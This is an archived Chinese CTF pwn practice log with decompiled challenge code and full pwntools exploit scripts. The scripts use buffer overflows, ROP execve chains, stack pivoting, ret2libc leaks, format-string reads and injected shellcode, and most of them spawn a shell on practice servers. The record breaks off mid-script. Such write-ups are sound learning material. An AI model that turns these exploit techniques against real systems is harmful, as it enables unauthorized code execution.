---
title: NSSCTF刷题记录
author: N1ght
blog_name: N1ght
blog_url: https://www.n1ght.cn/
source_url: https://www.n1ght.cn/2024/11/16/NSSCTF%E5%88%B7%E9%A2%98%E8%AE%B0%E5%BD%95
published_at: '2024-11-16'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- pwn
summary: NSSCTF刷题记录11.9[GDOUCTF 2023]真男人下120层123456789101112131415161718192021from pwn import *from ctypes import *import
  timecontext.log_level = 'debug'io = remote("nod...
license: 版权归原作者所有
content_hash: sha256:294f385fb83bd1d7f3785b16fcb6cb18326b7f4f59d11348253f161559e9c65b
---

> **原文标题**：NSSCTF刷题记录
> **作者 / 博客**：N1ght（[N1ght](https://www.n1ght.cn/)）
> **原文链接**：<https://www.n1ght.cn/2024/11/16/NSSCTF%E5%88%B7%E9%A2%98%E8%AE%B0%E5%BD%95>
> **发布日期**：2024-11-16 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 11.9

### [GDOUCTF 2023]真男人下120层

```python
from pwn import *
from ctypes import *
import time
context.log_level = 'debug'

io = remote("node4.anna.nssctf.cn",28832)

clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")

v4 = clibc.srand(int(time.time()))
v5 = clibc.srand(int(v4 % 3 - 1522127470))

time.sleep(1)
for i in range(121):
    choice = clibc.random()  % 4 + 1
    print(i)
    io.sendline(str(choice))

io.interactive()
```

### [MoeCTF 2022]ret2text

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  unsigned int v3; // eax
  int v4; // eax
  _BYTE buf[64]; // [rsp+0h] [rbp-40h] BYREF

  puts("I've prepared a gift for you, if you don't want to keep learning CET-4 words, find it out!");
  v3 = time(0LL);
  srand(v3);
  v4 = rand();
  learn[v4 % 100]();
  printf("Make a wish: ");
  read(0, buf, 0x64uLL);
  return 0;
}
```

注意一下对齐即可

```python
from struct import pack
from ctypes import *
from LibcSearcher import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
	context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
	ip = "node5.anna.nssctf.cn"
	port = 24806
	p = remote(ip, port)
else:
	p = process('./pwn')
	info("pid: {}".format(p.pid))

elf = ELF('./pwn')
#libc = ELF('./libc-2.23-x64.so')
bin_sh = 0x0000000004023FF
system = elf.sym['system']
rop = ROP("./pwn")
# rdi = rop.find_gadget(["pop rdi","ret"])[0]
offset = 0x40 + 8
payload = flat([cyclic(offset),0x0000000004014BF])
sl(payload)
inter()
```

### [NUSTCTF 2022 新生赛]ezPwn

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  char v4[10]; // [rsp+6h] [rbp-Ah] BYREF

  setbuf(_bss_start, 0LL);
  puts("Your name plz:");
  gets(v4);
  if ( v4[0] % 233 == 233 )
    system("cat flag");
  printf("Can you hack me? %s\n", v4);
  return 0;
}
```

```python
from struct import pack
from ctypes import *
from LibcSearcher import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
	context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
	ip = "node5.anna.nssctf.cn"
	port = 25730
	p = remote(ip, port)
else:
	p = process('./pwn')
	info("pid: {}".format(p.pid))

elf = ELF('./pwn')
#libc = ELF('./libc-2.23-x64.so')
offset = 18
cat_flag = 0x000000000402013

rop = ROP("./pwn")
r()
payload = flat([cyclic(offset),0x000000000401229])
sl(payload)
inter()
```

### [CISCN 2023 初赛]烧烤摊儿

发现负数有bug

```python
from struct import pack
from ctypes import *
# from LibcSearcher import *
from pwn import *
def s(a) : io.send(a)
def sa(a, b) : io.sendafter(a, b)
def sl(a) : io.sendline(a)
def sla(a, b) : io.sendlineafter(a, b)
def r() : return io.recv()
def pr() : print(io.recv())
def rl(a) : return io.recvuntil(a)
def inter() : io.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(io.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(io.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
	context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
	ip = "node4.anna.nssctf.cn"
	port = 28373
	io = remote(ip, port)
else:
	io = process('./pwn')
	info("pid: {}".format(io.pid))

elf = ELF('./pwn')
#libc = ELF('./libc-2.23-x64.so')
def shop():
    sl("1")
    sl("1")
    sl("-999999")
# for i in range(0,200):
    # shop()
shop()
sl("4")
sl("5")
from struct import pack

# Padding goes here
p = b'a'*0x28

p += pack('<Q', 0x000000000040a67e) # pop rsi ; ret
p += pack('<Q', 0x00000000004e60e0) # @ .data
p += pack('<Q', 0x0000000000458827) # pop rax ; ret
p += b'/bin//sh'
p += pack('<Q', 0x000000000045af95) # mov qword ptr [rsi], rax ; ret
p += pack('<Q', 0x000000000040a67e) # pop rsi ; ret
p += pack('<Q', 0x00000000004e60e8) # @ .data + 8
p += pack('<Q', 0x0000000000447339) # xor rax, rax ; ret
p += pack('<Q', 0x000000000045af95) # mov qword ptr [rsi], rax ; ret
p += pack('<Q', 0x000000000040264f) # pop rdi ; ret
p += pack('<Q', 0x00000000004e60e0) # @ .data
p += pack('<Q', 0x000000000040a67e) # pop rsi ; ret
p += pack('<Q', 0x00000000004e60e8) # @ .data + 8
p += pack('<Q', 0x00000000004a404b) # pop rdx ; pop rbx ; ret
p += pack('<Q', 0x00000000004e60e8) # @ .data + 8
p += pack('<Q', 0x4141414141414141) # padding
p += pack('<Q', 0x0000000000447339) # xor rax, rax ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000496710) # add rax, 1 ; ret
p += pack('<Q', 0x0000000000402404) # syscall
sl(p)

inter()
```

### [HDCTF 2023]KEEP ON

```c
__int64 vuln()
{
  char s[80]; // [rsp+0h] [rbp-50h] BYREF

  memset(s, 0, sizeof(s));
  puts("please show me your name: ");
  read(0, s, 0x48uLL);
  printf("hello,");
  printf(s);
  puts("keep on !");
  read(0, s, 0x60uLL);
  return 0LL;
}
```

是一个栈迁移

​`%16$p`​获取到rbp的地址

```sh
pwndbg> p/x 0x7ffe9c6c80b0-0x7ffe9c6c8060
$2 = 0x50
```

那就是-0x60

本地需要对齐

```python
from struct import pack
from ctypes import *
from LibcSearcher import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
	context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
	ip = "node4.anna.nssctf.cn"
	port = 28465
	p = remote(ip, port)
else:
	p = process('./pwn')
	info("pid: {}".format(p.pid))

elf = ELF('./pwn')
rop = ROP("./pwn")
rdi = rop.find_gadget(["pop rdi","ret"])[0]
ret = rop.find_gadget(["ret"])[0]
leave = rop.find_gadget(["leave","ret"])[0]
print(leave)
system = elf.sym['system']
#libc = ELF('./libc-2.23-x64.so')
offset = 0x50 + 8

r()
sl("%16$p")
rl("hello,")
fake_rbp = int(p.recvuntil("\n",drop=True).decode("utf-8"),16) - 0x60
success("fake_rbp: {:#x}".format(fake_rbp))

payload = flat([b"/bin/sh\x00",ret,rdi,fake_rbp,system])
payload = payload.ljust(0x50,b'\x00') + p64(fake_rbp) + p64(leave)
# debug()
s(payload)

inter()
```

### [SWPUCTF 2022 新生赛]Integer Overflow

检查安全机制

```sh
n1ght@DESKTOP-ISKQ7KA [13:50:34] [~/pwn/nss/SWPUCTF_2022_新生赛_Integer_Overflow]
-> % checksec pwn
[*] '/home/n1ght/pwn/nss/SWPUCTF_2022_\xe6\x96\xb0\xe7\x94\x9f\xe8\xb5\x9b_Integer_Overflow/pwn'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

```c
int overflow()
{
  int v1; // [esp+Ch] [ebp-Ch] BYREF

  puts("1.yes");
  puts("2.no");
  printf("Tell me your choice:");
  __isoc99_scanf("%d", &v1);
  if ( v1 != 1 )
  {
    if ( v1 == 2 )
      choice2();
    elsechoice();
  }
  choice1();
  return 0;
}
ssize_t choice1()
{
  _BYTE buf[20]; // [esp+8h] [ebp-20h] BYREF
  size_t nbytes[2]; // [esp+1Ch] [ebp-Ch] BYREF

  printf("\x1B[36m Good luck!!!\n\x1B[0m");
  printf("\x1B[5m Tell me your name now!\n\x1B[0m");
  printf("First input the length of your name:");
  __isoc99_scanf("%u", nbytes);
  if ( (int)nbytes[0] > 10 )
  {
    printf("\x1B[31m Are u kidding??\n\x1B[0m");
    exit(-1);
  }
  printf("\x1B[36m What's u name?\n\x1B[0m");
  return read(0, buf, nbytes[0]);
}
```

发现输入无符号整数，比较适合是int有符号整数，所以存在整数溢出

```python
from struct import pack
from ctypes import *
from LibcSearcher import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='i386')
if args['DEBUG']:
	context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
	ip = "node5.anna.nssctf.cn"
	port = 26538
	p = remote(ip, port)
else:
	p = process('./pwn')
	info("pid: {}".format(p.pid))

elf = ELF('./pwn')
#libc = ELF('./libc-2.23-x64.so')
sl("1")
sl("-1")
offset = 0x20 + 4

payload = flat([cyclic(offset)],elf.sym['system'],0xdeaf,next(elf.search(b'/bin/sh\x00')))

sl(payload)
inter()
```

### [HNCTF 2022 Week1]ezcmp

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  char buf[32]; // [rsp+0h] [rbp-50h] BYREF
  char src[44]; // [rsp+20h] [rbp-30h] BYREF
  unsigned int seed; // [rsp+4Ch] [rbp-4h]

  setbuf(stdin, 0LL);
  setbuf(stderr, 0LL);
  setbuf(stdout, 0LL);
  puts("GDB-pwndbg maybe useful");
  strcpy(src, "Ayaka_nbbbbbbbbbbbbbbbbb_pluss");
  strcpy(buff, src);
  seed = 1;
  srand(1u);
  enccrypt(buff);
  read(0, buf, 0x1EuLL);
  if ( strncmp(buff, buf, 0x1EuLL) )
  {
    puts("Oh No!You lose!!!");
    exit(0);
  }
  return system("/bin/sh");
}
```

```c
from struct import pack
from ctypes import *
from LibcSearcher import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
	context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
	ip = "xxx"
	port = 1111
	p = remote(ip, port)
else:
	p = process('./pwn')
	info("pid: {}".format(p.pid))

elf = ELF('./pwn')
#libc = ELF('./libc-2.23-x64.so')
# gdb.attach(p,"b *0x00000000040147A")
sl(flat([p64(0x144678aadc0e4072),p64(0x84b6e81a4c7eb0e2),p64(0xf426588abcee2052),p64(0x0000c8cb2c5e90c2)]))
# pause()
inter()
```

### [HUBUCTF 2022 新生赛]fmt

```c
int __fastcall __noreturn main(int argc, const char **argv, const char **envp)
{
  FILE *stream; // [rsp+8h] [rbp-68h]
  char format[32]; // [rsp+10h] [rbp-60h] BYREF
  char s[8]; // [rsp+30h] [rbp-40h] BYREF
  __int64 v6; // [rsp+38h] [rbp-38h]
  __int64 v7; // [rsp+40h] [rbp-30h]
  __int64 v8; // [rsp+48h] [rbp-28h]
  __int64 v9; // [rsp+50h] [rbp-20h]
  __int64 v10; // [rsp+58h] [rbp-18h]
  __int16 v11; // [rsp+60h] [rbp-10h]
  unsigned __int64 v12; // [rsp+68h] [rbp-8h]

  v12 = __readfsqword(0x28u);
  setvbuf(stdin, 0LL, 2, 0LL);
  setvbuf(stdout, 0LL, 2, 0LL);
  setvbuf(stderr, 0LL, 2, 0LL);
  stream = fopen("flag.txt", "r");
  *(_QWORD *)s = 0LL;
  v6 = 0LL;
  v7 = 0LL;
  v8 = 0LL;
  v9 = 0LL;
  v10 = 0LL;
  v11 = 0;
  if ( stream )
    fgets(s, 50, stream);
  HIBYTE(v11) = 0;
  while ( 1 )
  {
    puts("Echo as a service");
    gets(format);
    printf(format);
    putchar(10);
  }
}
```

```python
from struct import pack
from ctypes import *
from LibcSearcher import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
	context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
	ip = "node5.anna.nssctf.cn"
	port = 23522
	p = remote(ip, port)
else:
	p = process('./pwn')
	info("pid: {}".format(p.pid))

elf = ELF('./pwn')
# libc = ELF('./libc-2.23-x64.so')
r()
sl("%12$p%13$p%14$p%15$p%16$p%17$p")

s = p.recvuntil("\n",drop=True).decode('utf-8').split("0x")
for str in s:
    for i in range(len(str) -2,-1,-2):
        byte = str[i:i+2]
        print(chr(int(byte,16)),end="")
```

### [HNCTF 2022 Week1]ezr0p64

```c
ssize_t vuln()
{
  _BYTE buf[256]; // [rsp+0h] [rbp-100h] BYREF

  printf("Gift :%p\n", &puts);
  puts("Start your rop.");
  return read(0, buf, 0x200uLL);
}
```

发现给了一个puts的地址，可以算出system和bin_sh的值，然后rop即可

```python
from struct import pack
from ctypes import *
from LibcSearcher import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
	context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
	ip = "node5.anna.nssctf.cn"
	port = 22626
	p = remote(ip, port)
else:
	p = process('./pwn')
	info("pid: {}".format(p.pid))

elf = ELF('./pwn')
libc = ELF('./libc.so.6')
rop = ROP("./pwn")
rdi = rop.find_gadget(['pop rdi'])[0]
ret = rop.find_gadget(['ret'])[0]
rl("Gift :")
puts_addr = int(p.recvuntil("\n",drop=True),16)
success("puts addr: {:#x}".format(puts_addr))
libc_base = puts_addr - libc.sym['puts']
system_addr,bin_sh_addr = get_sb()

offset = 264
payload = flat([cyclic(offset),ret,rdi,bin_sh_addr,system_addr])
# print(puts_addr)
sl(payload)
inter()
```

### [SWPUCTF 2022 新生赛]shellcode？

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  init(argc, argv, envp);
  mmap((void *)0x30303000, 0x1000uLL, 7, 50, -1, 0LL);
  read(0, (void *)0x30303000, 0x64uLL);
  MEMORY[0x30303000]();
  return 0;
}
```

申请权限

```python
from struct import pack
from ctypes import *
from LibcSearcher import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
	context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
	ip = "node5.anna.nssctf.cn"
	port = 20999
	p = remote(ip, port)
else:
	p = process('./pwn')
	info("pid: {}".format(p.pid))

elf = ELF('./pwn')
#libc = ELF('./libc-2.23-x64.so')
sh = asm(shellcraft.sh())

sl(sh)
inter()
```

### [HNCTF 2022 WEEK2]ez_backdoor

```c
__int64 vuln()
{
  _BYTE buf[256]; // [rsp+0h] [rbp-100h] BYREF

  read(0, buf, 0x140uLL);
  return 0LL;
}
```

注意一下栈对齐

```python
from struct import pack
from ctypes import *
from LibcSearcher import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
	context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
	ip = "node4.anna.nssctf.cn"
	port = 28631
	p = remote(ip, port)
else:
	p = process('./pwn')
	info("pid: {}".format(p.pid))

elf = ELF('./pwn')
rop = ROP("./pwn")
ret = rop.find_gadget(["ret"])[0]
offset = 0x100 + 8
backdoor = elf.sym['backdoor']
payload = flat([cyclic(offset),ret,backdoor])
sl(payload)
inter()
```

### [HUBUCTF 2022 新生赛]singout

```sh
-> % nc node5.anna.nssctf.cn 23406
Here is your shell !,get you flag
root@pwn:~# tail *
root@pwn:~# sh: 1: flag.txt: not found
root@pwn:~# tail ./*
root@pwn:~# ./flag.txt: 1: ./flag.txt: NSSCTF{a015c1f8-1b81-4fda-8a54-48718370d2e6}: not found
root@pwn:~#
```

### [LitCTF 2023]狠狠的溢出涅~

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  char buf[91]; // [rsp+10h] [rbp-60h] BYREF
  unsigned __int8 v5; // [rsp+6Bh] [rbp-5h]
  int v6; // [rsp+6Ch] [rbp-4h]

  v6 = 0;
  setbuf(stdin, 0LL);
  setbuf(stdout, 0LL);
  setbuf(stderr, 0LL);
  puts("Leave your message:");
  read(0, buf, 0x200uLL);
  v5 = strlen(buf);
  if ( v5 > 0x50u )
  {
    puts("hacker");
    exit(0);
  }
  puts("Ok,Message Received");
  return 0;
}
```

发现了`strlen`​存在`\x00`​截断，然后打ret2libc即可，由于91注意对齐

```python
from struct import pack
from ctypes import *
from LibcSearcher import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
	context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
	ip = "node4.anna.nssctf.cn"
	port = 28631
	p = remote(ip, port)
else:
	p = process('./pwn')
	info("pid: {}".format(p.pid))

elf = ELF('./pwn')

libc = ELF('./libc-2.31.so')
rop = ROP("./pwn")
rdi = rop.find_gadget(['pop rdi'])[0]
ret = rop.find_gadget(['ret'])[0]
info("pop rdi;ret address: {:#x}".format(rdi))
offset = 0x60 + 8
payload1 = flat([ b'\x00'+cyclic(offset-1),rdi,elf.got['puts'],elf.plt['puts'],elf.sym['main']])
sl(payload1)
puts_addr = get_addr()
info("puts addr: {:#x}".format(puts_addr))
libc_base = puts_addr - libc.sym['puts']

system_addr,bin_sh = get_sb()

payload2 = flat([ b'\x00'+cyclic(offset-1),ret,rdi,bin_sh,system_addr])
sl(payload2)

inter()
```

### [HNCTF 2022 Week1]safe_shellcode

```python
from pwn import *
def s(a):
	p.send(a)
def sa(a, b):
	p.sendafter(a, b)
def sl(a):
	p.sendline(a)
def sla(a, b):
	p.sendlineafter(a, b)
def r():
	p.recv()
def pr():
	print(p.recv())
def rl(a):
	p.recvuntil(a)
def inter():
	p.interactive()
def debug():
    gdb.attach(p)
    pause()
context(os='linux', arch='amd64')
context.terminal = ['tmux', 'splitw', '-h']
if args['DEBUG']:
    context.log_level = 'debug'
if args['REMOTE']:
    p = remote('node5.anna.nssctf.cn', 29291)
else:
    p = process("./pwn")

# elf = ELF('./pwn')
#libc = ELF('./libc.so.6')
